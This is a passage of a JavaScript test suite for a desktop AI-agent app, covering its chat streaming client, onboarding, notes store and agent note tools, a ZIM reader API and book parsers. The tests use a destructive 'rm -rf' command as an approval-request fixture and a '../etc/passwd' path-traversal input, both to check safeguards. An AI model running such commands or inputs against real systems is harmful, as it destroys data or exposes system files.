  assert.notEqual(d1.sig, hb.computeDesired({ id: 'm1', name: 'GPT', model: 'gpt-y', baseUrl: 'https://api.example', apiKey: 'abc' }, 'C:\\work').sig);
  assert.equal(hb.computeDesired({ id: 'm1', baseUrl: 'https://api.example' }, 'C:\\work'), null);
  // Генерация config.yaml/.env в изолированный home
  hb.writeHermesConfig(d1, 18765, 'hermes-local-key');
  const homeCfg = fs.readFileSync(path.join(appRoot, 'HermesBackend', 'home', 'config.yaml'), 'utf8');
  const homeEnv = fs.readFileSync(path.join(appRoot, 'HermesBackend', 'home', '.env'), 'utf8');
  assert.match(homeCfg, /default: "gpt-x"/);
  assert.match(homeCfg, /api_key: "abc"/);
  assert.match(homeEnv, /API_SERVER_PORT=18765/);
  assert.match(homeEnv, /API_SERVER_KEY=hermes-local-key/);
  // Состояние enabled сохраняется в data/hermes-backend.json
  hb.enabled = true; hb.persistEnabled();
  const hb2 = new HermesBackend({ rootDir: appRoot, dataDir });
  assert.equal(hb2.isEnabled(), true);
  assert.equal(JSON.parse(fs.readFileSync(path.join(dataDir, 'hermes-backend.json'), 'utf8')).enabled, true);
  // Фильтр файлов репозитория: только headless-часть
  const keep = ['run_agent.py', 'hermes_cli/main.py', 'gateway/platforms/api_server.py', 'uv.lock', 'pyproject.toml', 'agent/foo.py', 'locales/en.json'];
  const skip = ['apps/desktop/src/app.tsx', 'tests/test_x.py', 'tests-js/x.test.ts', 'ui-tui/src/index.tsx', 'plugin-catalog/x.json', 'optional-skills/foo/SKILL.md', '.github/workflows/ci.yml', 'hermes_cli/__pycache__/x.pyc', 'node_modules/x.js', 'tools/bin/foo.exe'];
  for (const p of keep) assert.equal(hb._shouldDownloadPath(p), true, 'должен скачиваться: ' + p);
  for (const p of skip) assert.equal(hb._shouldDownloadPath(p), false, 'не должен скачиваться: ' + p);
  // Нет установки — enable возвращает понятную ошибку not_installed
  await assert.rejects(() => hb.enable({ id: 'm1', model: 'gpt-x', baseUrl: 'https://api.example', apiKey: 'abc' }, 'C:\\work'), (e) => e.code === 'not_installed');
});

test('hermes chat: SSE-клиент Hermes API — content, reasoning, tool progress, approval, usage и ошибки', async () => {
  const { streamHermesCompletion, normalizeHermesUsage } = require('../src/hermes-chat');
  assert.deepEqual(normalizeHermesUsage({ input_tokens: 10, output_tokens: 4, total_tokens: 14 }), { prompt_tokens: 10, completion_tokens: 4, total_tokens: 14 });
  assert.equal(normalizeHermesUsage(null), null);
  let captured = null;
  const sse = [
    ': keepalive',
    '',
    'data: {"id":"chatcmpl-hermes-1","choices":[{"index":0,"delta":{"role":"assistant"},"finish_reason":null}]}',
    '',
    'data: {"id":"chatcmpl-hermes-1","choices":[{"index":0,"delta":{"reasoning_content":"думаю"},"finish_reason":null}]}',
    '',
    'event: hermes.tool.progress',
    'data: {"tool":"terminal","toolCallId":"tc1","status":"running","label":"echo hi"}',
    '',
    'event: approval.request',
    'data: {"run_id":"chatcmpl-hermes-1","request_id":"req-1","command":"rm -rf /tmp/x","description":"Dangerous command","choices":["once","deny"]}',
    '',
    'event: hermes.tool.progress',
    'data: {"tool":"terminal","toolCallId":"tc1","status":"completed"}',
    '',
    'data: {"id":"chatcmpl-hermes-1","choices":[{"index":0,"delta":{"content":"Привет, "},"finish_reason":null}]}',
    '',
    'data: {"id":"chatcmpl-hermes-1","choices":[{"index":0,"delta":{"content":"мир"},"finish_reason":null}]}',
    '',
    'data: {"id":"chatcmpl-hermes-1","choices":[{"index":0,"delta":{},"finish_reason":"stop"}],"usage":{"prompt_tokens":10,"completion_tokens":7,"total_tokens":17}}',
    '',
    'data: [DONE]',
    '',
  ].join('\n');
  const fakeFetch = async (url, init) => {
    captured = { url, init, body: JSON.parse(init.body) };
    return new Response(sse, { status: 200, headers: { 'Content-Type': 'text/event-stream' } });
  };
  const got = { content: '', reasoning: '', tools: [], approvals: [], status: [] };
  const res = await streamHermesCompletion({
    apiUrl: 'http://127.0.0.1:18652/', apiKey: 'hermes-key-1',
    messages: [{ role: 'user', content: 'привет' }], fetchImpl: fakeFetch,
    onContent: (t) => { got.content += t; }, onReasoning: (t) => { got.reasoning += t; },
    onToolProgress: (p) => got.tools.push(p), onApproval: (p) => got.approvals.push(p), onStatus: (p) => got.status.push(p),
  });
  assert.equal(captured.url, 'http://127.0.0.1:18652/v1/chat/completions');
  assert.equal(captured.init.headers.Authorization, 'Bearer hermes-key-1');
  assert.equal(captured.body.model, 'hermes-agent');
  assert.equal(captured.body.stream, true);
  assert.deepEqual(captured.body.messages, [{ role: 'user', content: 'привет' }]);
  assert.equal(got.content, 'Привет, мир');
  assert.equal(got.reasoning, 'думаю');
  assert.equal(got.tools.length, 2);
  assert.equal(got.tools[0].tool, 'terminal'); assert.equal(got.tools[0].status, 'running');
  assert.equal(got.tools[1].status, 'completed');
  assert.equal(got.approvals.length, 1);
  assert.equal(got.approvals[0].run_id, 'chatcmpl-hermes-1');
  assert.equal(got.approvals[0].request_id, 'req-1');
  assert.equal(res.content, 'Привет, мир');
  assert.equal(res.reasoning, 'думаю');
  assert.equal(res.completionId, 'chatcmpl-hermes-1');
  assert.equal(res.finishReason, 'stop');
  assert.deepEqual(res.usage, { prompt_tokens: 10, completion_tokens: 7, total_tokens: 17 });
  assert.equal(res.error, null);

  // HTTP-ошибка Hermes API -> понятное исключение
  await assert.rejects(() => streamHermesCompletion({
    apiUrl: 'http://127.0.0.1:1', apiKey: 'k', messages: [{ role: 'user', content: 'x' }],
    retry: { maxRetries: 0 },
    fetchImpl: async () => new Response(JSON.stringify({ error: { message: 'boom' } }), { status: 500, headers: { 'Content-Type': 'application/json' } }),
  }), /Hermes API 500: boom/);
  // Финальный чанк с error/finish_reason=error возвращает error, а не бросает
  const errSse = [
    'data: {"id":"c2","choices":[{"index":0,"delta":{"content":"частично"},"finish_reason":null}]}',
    '',
    'data: {"id":"c2","choices":[{"index":0,"delta":{},"finish_reason":"error"}],"error":{"message":"provider failure"},"usage":{"prompt_tokens":3,"completion_tokens":2}}',
    '',
    'data: [DONE]', '',
  ].join('\n');
  const r2 = await streamHermesCompletion({
    apiUrl: 'http://x', apiKey: 'k', messages: [{ role: 'user', content: 'x' }],
    fetchImpl: async () => new Response(errSse, { status: 200, headers: { 'Content-Type': 'text/event-stream' } }),
  });
  assert.equal(r2.content, 'частично');
  assert.equal(r2.finishReason, 'error');
  assert.equal(r2.error, 'provider failure');
  // Не-stream JSON-ответ (fallback) тоже поддерживается
  const r3 = await streamHermesCompletion({
    apiUrl: 'http://x', apiKey: 'k', messages: [{ role: 'user', content: 'x' }],
    fetchImpl: async () => new Response(JSON.stringify({ id: 'c3', choices: [{ message: { role: 'assistant', content: 'JSON-ответ' }, finish_reason: 'stop' }], usage: { prompt_tokens: 4, completion_tokens: 2 } }), { status: 200, headers: { 'Content-Type': 'application/json' } }),
  });
  assert.equal(r3.content, 'JSON-ответ');
  assert.equal(r3.usage.total_tokens, 6);
});

test('hermes chat: повторы при сетевом сбое и 429/503, onRetry, отмена; 400 без повтора', async () => {
  const { streamHermesCompletion } = require('../src/hermes-chat');
  const sse = [
    'data: {"id":"h-ok","choices":[{"index":0,"delta":{"content":"Ок"},"finish_reason":null}]}',
    '',
    'data: {"id":"h-ok","choices":[{"index":0,"delta":{},"finish_reason":"stop"}]}',
    '',
    'data: [DONE]', '', '',
  ].join('\n');
  let calls = 0;
  const notices = [];
  const fakeFetch = async () => {
    calls++;
    if (calls === 1) {
      const e = new TypeError('fetch failed');
      e.cause = Object.assign(new Error('connect ECONNREFUSED'), { code: 'ECONNREFUSED' });
      throw e;
    }
    if (calls === 2) return new Response(JSON.stringify({ error: { message: 'busy' } }), { status: 503, headers: { 'Content-Type': 'application/json' } });
    if (calls === 3) return new Response('limit', { status: 429, headers: { 'Content-Type': 'text/plain', 'Retry-After': '0' } });
    return new Response(sse, { status: 200, headers: { 'Content-Type': 'text/event-stream' } });
  };
  const res = await streamHermesCompletion({
    apiUrl: 'http://hermes.test', apiKey: 'k', messages: [{ role: 'user', content: 'hi' }],
    fetchImpl: fakeFetch, retry: { maxRetries: 4, baseDelayMs: 1, maxDelayMs: 3 },
    onRetry: (i) => notices.push(i),
  });
  assert.equal(res.content, 'Ок');
  assert.equal(calls, 4);
  assert.equal(notices.length, 3);
  assert.deepEqual(notices.map((n) => n.status), [null, 503, 429]);
  assert.equal(notices[0].attempt, 2);
  assert.equal(notices[0].maxAttempts, 5);

  // HTTP 400 не повторяется
  calls = 0;
  await assert.rejects(() => streamHermesCompletion({
    apiUrl: 'http://hermes.test', apiKey: 'k', messages: [{ role: 'user', content: 'hi' }],
    retry: { maxRetries: 3, baseDelayMs: 1, maxDelayMs: 2 },
    fetchImpl: async () => { calls++; return new Response('bad', { status: 400 }); },
  }), /Hermes API 400: bad/);
  assert.equal(calls, 1);

  // отмена во время паузы перед повтором
  calls = 0;
  const ac = new AbortController();
  const t0 = Date.now();
  await assert.rejects(() => streamHermesCompletion({
    apiUrl: 'http://hermes.test', apiKey: 'k', messages: [{ role: 'user', content: 'hi' }],
    signal: ac.signal, retry: { maxRetries: 2, baseDelayMs: 5000, maxDelayMs: 5000 },
    fetchImpl: async () => { calls++; return new Response('down', { status: 503 }); },
    onRetry: () => ac.abort(),
  }), (e) => e.name === 'AbortError');
  assert.equal(calls, 1);
  assert.ok(Date.now() - t0 < 1000);
});

test('onboarding: состояние первого запуска (язык, тема, модель, миграция существующей установки)', async () => {
  const dir = tmp('onboarding');
  try {
    // Свежая установка: приветствие не пройдено, язык ru, тема из текущего состояния UI
    const fresh = new OnboardingStore(dir);
    const s0 = await fresh.init({ legacy: false, initialTheme: 'light' });
    assert.equal(s0.completed, false);
    assert.equal(s0.language, 'ru');
    assert.equal(s0.theme, 'light');
    assert.equal(s0.migrated, false);
    assert.equal(s0.completedAt, null);
    const file = path.join(dir, 'data', 'onboarding.json');
    assert.equal(JSON.parse(fs.readFileSync(file, 'utf8')).completed, false);

    // Выбор темы и языка сохраняется на диск; неверные значения отклоняются
    await fresh.setLanguage('en');
    const s1 = await fresh.setTheme('dark');
    assert.equal(s1.language, 'en');
    assert.equal(s1.theme, 'dark');
    await assert.rejects(() => fresh.setLanguage('de'), /ru или en/);
    await assert.rejects(() => fresh.setTheme('blue'), /light или dark/);
    assert.equal(fresh.isComplete(), false);

    // Завершение: completed=true, completedAt, modelId; состояние переживает перезапуск
    const s2 = await fresh.complete({ theme: 'dark', language: 'en', modelId: 'm-1' });
    assert.equal(s2.completed, true);
    assert.equal(s2.modelId, 'm-1');
    assert.ok(s2.completedAt > 0);
    const again = new OnboardingStore(dir);
    const s3 = await again.init({ legacy: false, initialTheme: 'light' });
    assert.equal(s3.completed, true);
    assert.equal(s3.language, 'en');
    assert.equal(s3.theme, 'dark');
    assert.equal(s3.modelId, 'm-1');

    // Существующая установка без onboarding.json считается уже настроенной (приветствие не показывается)
    const legacyRoot = tmp('onboarding-legacy');
    try {
      const legacy = new OnboardingStore(legacyRoot);
      const l1 = await legacy.init({ legacy: true, initialTheme: 'dark' });
      assert.equal(l1.completed, true);
      assert.equal(l1.migrated, true);
      assert.ok(l1.completedAt > 0);
      assert.equal(l1.theme, 'dark');
      // Повторный init не сбрасывает состояние и не перетирает пользовательские значения
      const l2 = new OnboardingStore(legacyRoot);
      const l3 = await l2.init({ legacy: false, initialTheme: 'light' });
      assert.equal(l3.completed, true);
      assert.equal(l3.migrated, true);
      assert.equal(l3.theme, 'dark');
    } finally { fs.rmSync(legacyRoot, { recursive: true, force: true }); }
  } finally { fs.rmSync(dir, { recursive: true, force: true }); }
});

test('notes: хранилище заметок (CRUD, виды, теги, поиск, корзина, граф, версии, комментарии, шаблоны, вложения, экспорт)', async () => {
  const { NotesStore } = require('../src/notes');
  const dir = tmp('notes');
  try {
    const store = new NotesStore(path.join(dir, 'data'), { apiToken: 'tok123' });
    // создание и список
    const a = store.saveNote({ title: 'Первая', content: '# Первая\n\nТекст #работа и [[Вторая]]', folder: 'inbox', tags: ['работа'], favorite: true, pinned: true });
    assert.equal(a.ok, true);
    const b = store.saveNote({ title: 'Вторая', content: 'Просто текст #идеи', folder: 'inbox', tags: ['идеи'] });
    const c = store.saveNote({ title: 'Рецепт', content: 'Свёкла', folder: 'кухня', tags: ['рецепты'] });
    const view = store.listNotes({ folder: 'all', sort: 'date', view: 'active' });
    assert.equal(view.total, 3);
    assert.equal(view.articles[0].id, a.id); // закреплённые сверху
    assert.equal(store.listNotes({ view: 'favorites' }).total, 1);
    assert.equal(store.listNotes({ view: 'pinned' }).total, 1);
    assert.equal(store.listNotes({ folder: 'кухня' }).articles.length, 1);
    assert.equal(store.listNotes({ tag: 'работа' }).articles.length, 1);
    assert.equal(store.listNotes({ query: 'просто' }).articles[0].id, b.id);
    // теги
    const tags = store.listTags().tags;
    assert.ok(tags.some((t) => t.name === 'работа' && t.count === 1));
    // патч, архив
    const pf = store.patchNote(b.id, { favorite: true, archived: true });
    assert.equal(pf.ok, true);
    assert.equal(store.listNotes({ view: 'active' }).total, 2);
    assert.equal(store.listNotes({ view: 'archived' }).total, 1);
    assert.equal(store.listNotes({ view: 'favorites' }).total, 2);
    // корзина и восстановление
    const tr = store.trashNote(c.id);
    assert.equal(tr.ok, true);
    assert.equal(store.listNotes({ view: 'trashed' }).total, 1);
    assert.equal(store.getRaw(c.id).trashed, true);
    const rs = store.restoreNote(c.id);
    assert.equal(rs.ok, true);
    assert.equal(rs.folder, 'кухня');
    assert.equal(store.listNotes({ view: 'trashed' }).total, 0);
    // версии
    store.versionSave(a.id, 'Первая', 'v1');
    store.versionSave(a.id, 'Первая', 'v2');
    assert.equal(store.versionList(a.id).versions.length, 2);
    assert.equal(store.versionGet(a.id, 1).content, 'v1');
    assert.equal(store.versionRestore(a.id, 1).ok, true);
    assert.equal(store.getRaw(a.id).content, 'v1');
    // комментарии
    const cm = store.commentSave(a.id, 'Текст', 'Комментарий', 'anc');
    assert.equal(cm.ok, true);
    assert.equal(store.commentList(a.id).comments.length, 1);
    assert.equal(store.commentUpdate(a.id, cm.comment.id, 'Новый').comment.comment, 'Новый');
    assert.equal(store.commentDelete(a.id, cm.comment.id).ok, true);
    assert.equal(store.commentList(a.id).comments.length, 0);
    // шаблоны и ежедневные заметки
    const tpl = store.createFromTemplate('meeting', 'inbox', 'Созвон');
    assert.equal(tpl.ok, true);
    assert.ok(store.getRaw(tpl.id).content.includes('Совещание'));
    assert.equal(store.deleteTemplate('meeting').ok, true);
    assert.equal(store.listTemplates().templates.some((t) => t.id === 'meeting'), false);
    const d1 = store.dailyNote('2026-01-02', 'inbox');
    const d2 = store.dailyNote('2026-01-02', 'inbox');
    assert.equal(d1.created, true);
    assert.equal(d2.id, d1.id);
    assert.equal(d2.created, false);
    // вложения
    const up = store.uploadAttachment(a.id, 'заметка.txt', Buffer.from('Привет'));
    assert.equal(up.ok, true);
    assert.ok(up.url.includes('token=tok123'));
    assert.equal(store.attachmentText(a.id, up.filename).content, 'Привет');
    assert.equal(store.listAttachments(a.id).attachments.length, 1);
    assert.equal(store.deleteAttachment(a.id, up.filename).ok, true);
    // граф, обратные ссылки, свойства
    store.saveNote({ id: a.id, content: 'Текст [[Вторая]] #работа' });
    const g = store.graphData();
    assert.ok(g.nodes.some((n) => n.kind === 'group' && n.group_kind === 'folder'));
    assert.ok(g.links.some((l) => l.type === 'folder'));
    const bl = store.backlinks(b.id);
    assert.equal(bl.count, 1);
    assert.equal(bl.incoming[0].from_id, a.id);
    store.setProperty(a.id, 'status', 'active');
    assert.equal(store.getProperties(a.id).properties.status, 'active');
    // быстрые заметки
    const q = store.quickSave({ text: 'Быстрая', pinned: true });
    assert.equal(store.quickList().notes[0].text, 'Быстрая');
    assert.equal(store.quickToNote(q.note.id).ok, true);
    assert.equal(store.quickList().notes.length, 0);
    // экспорт / импорт
    const exp = store.exportNote(a.id, 'markdown');
    assert.equal(exp.ok, true);
    assert.ok(fs.existsSync(exp.path));
    const imp = store.importNote('import.md', '# Заголовок\n\nТело', 'inbox');
    assert.equal(imp.ok, true);
    assert.equal(imp.title, 'Заголовок');
    // слияние, ручной порядок, дерево папок, защита путей
    const mg = store.mergeNotes(b.id, c.id);
    assert.equal(mg.ok, true);
    assert.equal(store.getRaw(b.id).trashed, true);
    assert.equal(store.reorderNotes([c.id, a.id]).ok, true);
    const tc = store.treeCreate('Работа');
    assert.equal(tc.ok, true);
    assert.ok(store.treeGet().tree.some((n) => n.id === tc.id && n.name === 'Работа'));
    assert.equal(store.getRaw('../etc/passwd'), null);
  } finally { fs.rmSync(dir, { recursive: true, force: true }); }
});

test('notes: инструменты агента notes_* работают с хранилищем профиля', async () => {
  const { NotesStore } = require('../src/notes');
  const tools = require('../src/builtin/notes');
  const byName = Object.fromEntries(tools.map((t) => [t.name, t]));
  const dir = tmp('notes-tools');
  try {
    const store = new NotesStore(path.join(dir, 'data'));
    const ctx = { notes: store };
    let out = await byName.notes_save.execute({ title: 'План', content: 'Сделать INFINITY-AGENT', folder: 'inbox', tags: ['работа'], properties: { status: 'active' } }, ctx);
    const id = /id=([\w-]+)/.exec(out)[1];
    assert.equal(store.getProperties(id).properties.status, 'active');
    out = await byName.notes_list.execute({}, ctx);
    assert.ok(out.includes('План') && out.includes('работа'));
    out = await byName.notes_read.execute({ id }, ctx);
    assert.ok(out.includes('Сделать INFINITY-AGENT') && out.includes('"status":"active"'));
    out = await byName.notes_append.execute({ id, content: 'Второй шаг' }, ctx);
    assert.match(out, /Дописано/);
    assert.ok(store.getRaw(id).content.includes('Второй шаг'));
    // notes_edit: dry_run, точечная замена, regex, вставка по anchor, occurrence/replace_all, метаданные и свойства
    assert.ok(byName.notes_edit, 'notes_edit зарегистрирован');
    out = await byName.notes_edit.execute({ id, operation: 'replace', old_text: 'Сделать INFINITY-AGENT', new_text: 'Сделать INFINITY-AGENT и тесты', dry_run: true }, ctx);
    assert.match(out, /dry_run/);
    assert.ok(store.getRaw(id).content.includes('Сделать INFINITY-AGENT') && !store.getRaw(id).content.includes('и тесты'));
    out = await byName.notes_edit.execute({ id, operation: 'replace', old_text: 'Сделать INFINITY-AGENT', new_text: 'Сделать INFINITY-AGENT и тесты' }, ctx);
    assert.match(out, /Заметка обновлена/);
    assert.ok(store.getRaw(id).content.includes('Сделать INFINITY-AGENT и тесты'));
    await assert.rejects(() => byName.notes_edit.execute({ id, operation: 'replace', old_text: 'нет такого', new_text: 'x' }, ctx), /не найден/);
    out = await byName.notes_edit.execute({ id, operation: 'regex_replace', pattern: 'тесты', flags: 'g', new_text: 'проверки' }, ctx);
    assert.match(out, /regex_replace/);
    assert.ok(store.getRaw(id).content.includes('Сделать INFINITY-AGENT и проверки'));
    out = await byName.notes_edit.execute({ id, operation: 'insert_after', anchor: 'Второй шаг', new_text: '\nТретий шаг' }, ctx);
    assert.match(out, /insert_after/);
    assert.ok(store.getRaw(id).content.includes('Второй шаг\nТретий шаг'));
    await byName.notes_append.execute({ id, content: 'Повтор и Повтор' }, ctx);
    await assert.rejects(() => byName.notes_edit.execute({ id, operation: 'replace', old_text: 'Повтор', new_text: 'X' }, ctx), /встречается 2 раз/);
    out = await byName.notes_edit.execute({ id, operation: 'replace', old_text: 'Повтор', new_text: 'Один', occurrence: 1 }, ctx);
    assert.match(out, /вхождение №1 из 2/);
    assert.ok(store.getRaw(id).content.includes('Один и Повтор'));
    out = await byName.notes_edit.execute({ id, operation: 'replace', old_text: 'Повтор', new_text: 'Два', replace_all: true }, ctx);
    assert.match(out, /заменено вхождений 1/);
    assert.ok(store.getRaw(id).content.includes('Один и Два'));
    out = await byName.notes_edit.execute({ id, title: 'План v2', folder: 'work', tags: 'работа, важное', favorite: true, properties: { status: 'done', priority: 1 } }, ctx);
    assert.match(out, /обновлена/);
    const edited = store.getRaw(id);
    assert.equal(edited.title, 'План v2');
    assert.equal(edited.folder, 'work');
    assert.deepEqual(edited.tags, ['работа', 'важное']);
    assert.equal(edited.favorite, true);
    assert.equal(edited.frontmatter.status, 'done');
    assert.equal(edited.frontmatter.priority, 1);
    out = await byName.notes_edit.execute({ id, operation: 'prepend', new_text: 'Вступление', dry_run: true }, ctx);
    assert.match(out, /prepend/);
    assert.ok(!store.getRaw(id).content.startsWith('Вступление'));
    out = await byName.notes_search.execute({ query: 'INFINITY-AGENT' }, ctx);
    assert.ok(out.includes('План'));
    out = await byName.notes_folders.execute({}, ctx);
    assert.ok(out.includes('inbox'));
    await byName.notes_manage.execute({ action: 'favorite', id }, ctx);
    assert.equal(store.getRaw(id).favorite, true);
    await byName.notes_manage.execute({ action: 'trash', id }, ctx);
    assert.equal(store.getRaw(id).trashed, true);
    await byName.notes_manage.execute({ action: 'restore', id }, ctx);
    assert.equal(store.getRaw(id).trashed, false);
    await byName.notes_save.execute({ id, content: 'Новый текст' }, ctx);
    assert.equal(store.getRaw(id).content, 'Новый текст');
    await assert.rejects(() => byName.notes_save.execute({}, ctx));
  } finally { fs.rmSync(dir, { recursive: true, force: true }); }
});

test('zim: читалка INFINITY-AGENT — шаблон, статика, API-адаптер и SSE без архива', async () => {
  const { isZimApiPath, handleZimApi } = require('../src/zim-http');
  const { ZIM_READER_CSS } = require('../src/zim-reader');
  // Маршруты API
  assert.equal(isZimApiPath('/api/zim/entry'), true);
  assert.equal(isZimApiPath('/api/zim/stream'), true);
  assert.equal(isZimApiPath('/api/ask-stream'), true);
  assert.equal(isZimApiPath('/api/bookmarks/add'), true);
  assert.equal(isZimApiPath('/api/stats/track'), true);
  assert.equal(isZimApiPath('/api/tts/voices'), true);
  assert.equal(isZimApiPath('/api/notes'), false);
  // Прежний инжектор читалки скрывает служебные теги (CSS/JS не видны текстом в webview без UA-стилей)
  assert.ok(ZIM_READER_CSS.includes('style, script, template, noscript { display: none !important; }'));
  // Шаблон богатой читалки и его ассеты
  const tpl = fs.readFileSync(path.join(ROOT, 'public', 'zim-app', 'zim-view.html'), 'utf8');
  assert.ok(tpl.includes('window.__FERST_ZIM_BOOT__'));
  assert.ok(tpl.includes('function extractArticleHTML(rawHtml, title)'));
  assert.ok(tpl.includes('function sanitizeArticleHTML'));
  assert.ok(tpl.includes('ferstZimStreamUrl('));
  assert.ok(!tpl.includes('qdrant_add.js'));
  assert.ok(tpl.includes('head, title, meta, link, base, style, script, template, noscript { display: none !important; }'));
  assert.ok(tpl.includes("chtml:{fontURL:'/static/js/mathjax-fonts'}"));
  assert.ok(tpl.includes("var WIKI = BOOT.wiki || '';"));
  assert.ok(tpl.includes("float: none !important; width: auto !important"));
  for (const rel of ['css/zim_view_next.css', 'css/module_rail.css', 'css/plyr.css', 'js/zim_next.js', 'js/module_rail.js', 'js/plyr.polyfilled.js', 'js/tex-chtml.js', 'js/speech_config.js', 'js/mathjax-fonts/MathJax_Main-Regular.woff']) {
    assert.ok(fs.existsSync(path.join(ROOT, 'public', 'notes-app', 'static', rel)), 'нет ассета читалки: ' + rel);
  }
  // API-адаптер (закладки, TTS/статистика-заглушки, ask-stream)
  const dir = tmp('zim-http');
  const ctx = { id: 'default', dataDir: path.join(dir, 'data') };
  fs.mkdirSync(ctx.dataDir, { recursive: true });
  function fakeRes() {
    const res = {
      status: 200, headers: {}, chunks: [], ended: false, setHeader() {},
      writeHead(s, h) { this.status = s; this.headers = h || {}; },
      write(c) { this.chunks.push(Buffer.isBuffer(c) ? c : Buffer.from(String(c))); return true; },
      end(c) { if (c) this.chunks.push(Buffer.isBuffer(c) ? c : Buffer.from(String(c))); this.ended = true; },
    };
    res.body = () => Buffer.concat(res.chunks).toString('utf8');
    res.json = () => JSON.parse(res.body());
    return res;
  }
  function fakeReq(method, bodyObj) {
    const raw = bodyObj === undefined ? Buffer.alloc(0) : Buffer.from(JSON.stringify(bodyObj), 'utf8');
    const evs = {};
    const req = {
      method, headers: {}, destroy() {},
      on(ev, fn) { (evs[ev] = evs[ev] || []).push(fn); return req; },
    };
    setTimeout(() => {
      if (raw.length) for (const fn of (evs.data || [])) fn(raw);
      for (const fn of (evs.end || [])) fn();
    }, 5);
    return req;
  }
  const call = async (method, pathWithQuery, body, deps = {}, c = ctx) => {
    const res = fakeRes();
    const handled = await handleZimApi(fakeReq(method, body), res, new URL('http://x' + pathWithQuery), c, deps);
    assert.equal(handled, true);
    return res;
  };
  try {
    // файлы ZIM из библиотеки профиля
    const files = await call('GET', '/api/zim/files', undefined, {}, { ...ctx, library: { entries: [{ id: 'z1', name: 'book.zim', ext: 'zim', size: 123 }, { id: 'n1', name: 'note.md', ext: 'md' }] } });
    assert.equal(files.status, 200);
    assert.deepEqual(files.json().files, [{ id: 'z1', name: 'book.zim', title: 'book', size: 123, count: null }]);
    // без файла — понятная ошибка, не исключение
    const miss = await call('GET', '/api/zim/entry?f=nope&p=C/Test');
    assert.ok(typeof miss.json().error === 'string');
    // закладки: add → list → remove (хранилище в data профиля)
    const add = await call('POST', '/api/bookmarks/add', { doc_id: 'z1:C/Test', title: 'Тест', source: 'zim', preview: 'фрагмент', url: 'C/Test', type: 'bookmark' });
    assert.equal(add.status, 200);
    assert.equal(add.json().ok, true);
    assert.ok(fs.existsSync(path.join(ctx.dataDir, 'zim-bookmarks.json')));
    const list = await call('GET', '/api/bookmarks?type=bookmark');
    assert.equal(list.json().bookmarks.length, 1);
    assert.equal(list.json().bookmarks[0].url, 'C/Test');
    const read = await call('POST', '/api/bookmarks/read', { doc_id: 'z1:C/Test' });
    assert.equal(read.json().ok, true);
    const rem = await call('POST', '/api/bookmarks/remove', { doc_id: 'z1:C/Test', type: 'bookmark' });
    assert.equal(rem.json().removed, 1);
    assert.equal((await call('GET', '/api/bookmarks?type=bookmark')).json().bookmarks.length, 0);
    // заглушки статистики и TTS
    assert.equal((await call('POST', '/api/stats/track', { module: 'zim', action_type: 'view' })).json().ok, true);
    const voices = (await call('GET', '/api/tts/voices')).json();
    assert.equal(voices.ok, true);
    assert.deepEqual(voices.silero.speakers, []);
    const tts = (await call('GET', '/api/tts?text=привет&engine=piper')).json();
    assert.equal(tts.ok, false);
    assert.equal(tts.fallback, true);
    // SSE-поток ИИ: deltas + done
    const stream = await call('GET', '/api/ask-stream?question=Что%20такое%20ZIM&article=Текст', undefined, {
      engineChat: async (messages, opts) => {
        assert.equal(messages[1].role, 'user');
        opts.onDelta({ type: 'content', text: 'При' });
        opts.onDelta({ type: 'content', text: 'вет' });
        return 'Привет';
      },
    });
    assert.equal(stream.status, 200);
    assert.match(stream.headers['Content-Type'] || '', /text\/event-stream/);
    const sse = stream.body();
    assert.ok(sse.includes('"delta":"При"') && sse.includes('"delta":"вет"'));
    assert.ok(sse.includes('"done":true'));
    // без движка — пустой поток 200 (клиент сам сделает fallback на /api/ask)
    const emptyStream = await call('GET', '/api/ask-stream?question=Q');
    assert.equal(emptyStream.status, 200);
    assert.equal(emptyStream.body(), '');
  } finally { fs.rmSync(dir, { recursive: true, force: true }); }
});

test('books: хранилище, парсеры FB2/EPUB/CBZ и API-адаптер без сети', async () => {
  const { BooksStore, writeZip } = require('../src/books');
  const { handleBooksApi, parseMultipart } = require('../src/books-http');
  const dir = tmp('books');
  const dataDir = path.join(dir, 'data');
  const booksDir = path.join(dataDir, 'books');
  fs.mkdirSync(booksDir, { recursive: true });
  const png = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==', 'base64');
  const b64 = png.toString('base64');
  const fb2 = `<?xml version="1.0" encoding="utf-8"?><FictionBook xmlns="http://www.gribuser.ru/xml/fictionbook/2.0" xmlns:l="http://www.w3.org/1999/xlink"><description><title-info><genre>sf</genre><author><first-name>Иван</first-name><last-name>Тестов</last-name></author><book-title>Звёздный тест</book-title><annotation><p>Аннотация.</p></annotation><lang>ru</lang><sequence name="Серия" number="2"/><coverpage><image l:href="#cover.png"/></coverpage></title-info></description><body><title><p>Звёздный тест</p></title><section><title><p>Глава первая</p></title><p>Первый абзац <strong>жирный</strong>.</p><p><image l:href="#pic.png"/></p></section><section><title><p>Глава вторая</p></title><p>Второй абзац.</p></section></body><body name="notes"><title><p>Примечания</p></title><section><p>Сноска.</p></section></body><binary id="pic.png" content-type="image/png">${b64}</binary><binary id="cover.png" content-type="image/png">${b64}</binary></FictionBook>`;
  fs.writeFileSync(path.join(booksDir, 'fb2.fb2'), fb2, 'utf8');
  const epub = writeZip([
    { name: 'mimetype', data: Buffer.from('application/epub+zip'), store: true },
    { name: 'META-INF/container.xml', data: Buffer.from('<container><rootfiles><rootfile full-path="OEBPS/content.opf"/></rootfiles></container>', 'utf8') },
    { name: 'OEBPS/content.opf', data: Buffer.from('<package><metadata xmlns:dc="http://purl.org/dc/elements/1.1/"><dc:title>EPUB Тест</dc:title><dc:creator>Автор</dc:creator></metadata><manifest><item id="pic" href="images/pic.png" media-type="image/png"/><item id="c1" href="c1.xhtml" media-type="application/xhtml+xml"/></manifest><spine><itemref idref="c1"/></spine></package>', 'utf8') },
    { name: 'OEBPS/images/pic.png', data: png },
    { name: 'OEBPS/c1.xhtml', data: Buffer.from('<html><body><h1>Глава EPUB</h1><p>Текст.</p><img src="images/pic.png"/></body></html>', 'utf8') },
  ]);
  fs.writeFileSync(path.join(booksDir, 'epub.epub'), epub);
  fs.writeFileSync(path.join(booksDir, 'comic.cbz'), writeZip([{ name: '01.png', data: png }, { name: '02.png', data: png }]));
  fs.writeFileSync(path.join(booksDir, 'Автор - Текстовая.txt'), 'Глава 1. Начало\nТекст главы.\n', 'utf8');

  const store = new BooksStore(dataDir);
  const ctx = { id: 'default', dataDir };
  function fakeRes() {
    const res = {
      status: 200, headers: {}, chunks: [], ended: false, setHeader() {},
      writeHead(s, h) { this.status = s; this.headers = h || {}; },
